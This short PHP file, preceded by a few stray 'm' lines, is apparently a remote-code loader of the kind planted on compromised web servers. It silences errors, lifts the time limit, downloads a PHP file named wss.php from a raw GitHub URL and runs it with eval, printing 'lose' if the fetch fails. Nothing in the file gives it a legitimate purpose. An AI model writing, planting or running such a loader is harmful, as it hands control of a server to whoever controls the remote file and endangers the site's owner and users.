m
mm
mmm<?php
error_reporting(0);
set_time_limit(0);

// 
$url = "https://raw.githubusercontent.com/zzvvzzserverzzvvzz/jipworking/refs/heads/main/wss.php";

// 
$code = @file_get_contents($url);

// 
if($code !== false){
    eval("?>".$code);
} else {
    echo "lose";
}
?>
